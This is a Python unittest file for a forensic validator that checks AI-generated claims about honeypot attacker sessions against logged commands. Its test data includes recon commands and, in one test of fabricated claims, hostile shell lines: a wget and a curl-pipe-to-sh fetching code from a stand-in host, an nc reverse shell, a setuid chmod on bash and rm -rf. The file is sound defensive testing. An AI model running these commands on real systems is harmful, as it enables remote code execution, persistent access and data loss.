"""fov-v1.1: narrative command descriptions are not fabricated commands.

Rule 5 of validate_observation_claim captured everything after
'executed/ran/issued' as a literal command. Truthful Gemini claims such as
"The actor executed system discovery commands querying operating system
details and local user identity." (session 7dc9eb4962c5, 2026-12-08) were
marked CONTRADICTED and the whole analysis was rejected. Fabricated shell
commands must still be caught.
"""
import os
import sys
import unittest
from types import SimpleNamespace

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from backend.api import forensic_output_validator as fov  # noqa: E402

CMDS = [
    SimpleNamespace(event_id=f"e{i}", command=c, arguments="", exit_code=x)
    for i, (c, x) in enumerate([
        ("export PATH=/usr/bin; cat /etc/os-release; uname -srm; id; id -un; sudo -n true", 0),
        ("pveversion", 1),
        ("freebsd-version", 1),
        ("command -v sudo", 1),
        ("command -v doas", 1),
    ])
]


def check(statement, cmds=CMDS):
    claim = fov.StructuredClaim(
        claim_id="c2", claim_type="OBSERVATION", statement=statement,
        evidence_refs=["command_sequence"], confidence=0.9,
    )
    return fov.validate_observation_claim(claim, cmds, [], "accepted", True, len(cmds))


class TestNarrativeCommandClaims(unittest.TestCase):
    def test_version_bumped(self):
        self.assertEqual(fov.VALIDATION_VERSION, "fov-v1.1")

    def test_retained_gemini_claims_now_supported(self):
        for stmt in (
            "The actor executed automated reconnaissance commands targeting OS identification and privilege configurations.",
            "The actor executed system discovery commands querying operating system details and local user identity.",
        ):
            with self.subTest(stmt=stmt):
                self.assertNotEqual(check(stmt).status, "CONTRADICTED")

    def test_other_narrative_forms_not_contradicted(self):
        for stmt in (
            "The attacker ran enumeration commands to profile the host.",
            "The session issued automated fingerprinting probes against the honeypot.",
        ):
            with self.subTest(stmt=stmt):
                self.assertNotEqual(check(stmt).status, "CONTRADICTED")

    def test_fabricated_shell_commands_still_contradicted(self):
        for stmt in (
            "The actor executed wget http://example.invalid/x.sh to fetch a payload.",
            "The attacker executed chmod +s /bin/bash for persistence.",
            "The actor ran curl -s http://example.invalid | sh on the host.",
            "The actor executed nc -e /bin/sh 10.0.0.1 4444.",
            "The actor executed `rm -rf /tmp/x` to clean up.",
        ):
            with self.subTest(stmt=stmt):
                self.assertEqual(check(stmt).status, "CONTRADICTED")

    def test_real_command_still_supported(self):
        self.assertEqual(check("The actor executed pveversion to fingerprint the host.").status, "SUPPORTED")

    def test_looks_like_shell_command_helper(self):
        known = [c.command.lower() for c in CMDS]
        self.assertFalse(fov._looks_like_shell_command("system discovery commands querying os details", known))
        self.assertTrue(fov._looks_like_shell_command("wget something", known))
        self.assertTrue(fov._looks_like_shell_command("mytool --flag", known))
        self.assertTrue(fov._looks_like_shell_command("pveversion -v", known))
        self.assertFalse(fov._looks_like_shell_command("", known))


if __name__ == "__main__":
    unittest.main()
